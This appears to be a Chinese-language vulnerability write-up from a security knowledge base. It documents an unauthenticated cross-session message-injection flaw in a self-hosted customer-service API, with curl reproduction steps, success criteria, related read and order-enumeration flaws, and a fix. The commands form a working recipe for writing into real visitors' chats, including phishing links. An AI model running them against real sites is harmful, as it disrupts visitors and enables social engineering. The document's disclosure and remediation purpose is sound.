# 自建客服 /kefu/api.php act=user_send：缺会话归属校验 → 未认证向任意访客会话注入消息

## 1. 前置条件
- 目标存在 `/kefu/` 自建客服模块（`GET /kefu/chat.html` 返回 200）。
- 目标 `session_id` 已存在：自增整数，可先用同站 `act=user_pull` 遍历确认哪个 sid 有会话。
- 无需账号 / Cookie / Token。全程建议 `curl -sk --noproxy '*'` 直连（走平台代理访问此类站点常 TLS EOF）。
- **合规**：只打自己创建的测试会话；写真实访客会话属于对外部用户的实际干扰。

## 2. 接口形态
```
POST /kefu/api.php?act=user_send
Content-Type: application/x-www-form-urlencoded

session_id=123&content=sec-write-probe-139
```
服务端只用 `session_id` + `content` 定位并写库，**不校验** Cookie/Token、也不校验该会话是否属于调用者。

## 3. 复现（三步，缺一不算成立）

### 3.1 从公开前端确认参数（别猜）
```bash
curl -sk --noproxy '*' 'https://<TARGET>/kefu/chat.html' \
  | grep -nE "api\.php|user_send|user_pull|session_id|content"
```
应能看到 `var API='api.php'` 与 `user_send` / `session_id` 等字面量。

### 3.2 写入
```bash
curl -sk --noproxy '*' -X POST 'https://<TARGET>/kefu/api.php?act=user_send' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'session_id=123&content=sec-write-probe-139'
# HTTP/2 200
# {"code":0,"msg":"ok","data":{"user_msg_id":588,...}}
```
`user_msg_id` 是服务端分配的新消息 id —— 有它就说明**落库**了，而不只是回显。

### 3.3 回读确认（实锤判据）
```bash
curl -sk --noproxy '*' \
  "https://<TARGET>/kefu/api.php?act=user_pull&session_id=123&after=0"
# 200，消息列表中出现：
# {"msg_id":588,"content":"sec-write-probe-139","role":0,...}
```
`msg_id` 与 3.2 返回的 `user_msg_id` 一致 + `content` 逐字相同 = 跨会话写入成立。

## 4. 判据与边界
| 现象 | 结论 |
|---|---|
| `code:0` + `user_msg_id`，且 `user_pull` 能回读到同一 msg_id | **成立**（未认证跨会话写入） |
| 只有 `code:0`、回读无此条 | 不成立（可能只是回显/写入了别的表） |
| `code!=0` / data 空 | 多半是 session_id 不存在，不是"鉴权失败" |
| 传 `role=1` 不生效，回读 `role=0` | **不能冒充客服**，只能以访客身份注入（定级 low 的依据） |

能力边界（写报告必须写清）：只能发访客侧消息、role 固定为 0，无法直接以客服口吻下发通知；
但可以污染会话内容、插入钓鱼文案/链接，对商家客服形成社工面。

## 5. 常见失败原因
1. **session_id 不存在**：这是自增 id，没有对应会话时写入无处落地；先 `user_pull` 确认。
2. **方法/编码不对**：必须 POST + `application/x-www-form-urlencoded`；写成 GET 拼参或 JSON 常被忽略。
3. **代理污染**：本机代理会让 TLS 握手失败（`curl: (35) SSL_EOF`），用 `--noproxy '*'` 直连。
4. **误判"可冒充客服"**：`role` 由服务端硬编码，客户端参数无效。
5. **只打了一次没回读**：`code:0` 在很多实现里是"请求已处理"，不代表数据落到了目标会话。

## 6. 关联（同一鉴权缺口，评估时合并列项）
- `act=user_pull`：零鉴权 + session_id 遍历 → 读任意访客完整会话
  （知识库 `kefu-api-user-pull-session-idor-unauth-chat-export`，id 605）。
- `act=order_info`：零鉴权任意订单查询
  （知识库 `kefu-api-order-info-unauth-order-enumeration`，id 673）。
- 读 + 写 + 订单三面共用同一个"只靠 query/body 参数定位对象、没有归属校验"的模型，
  单点修复时必须整组 action 一起加鉴权。

## 7. 修复建议
`user_send` 必须校验访客会话票据（签名 sid / 一次性 token）与会话归属；服务端不得接受任意
`session_id`；写接口同时加频控与内容审核。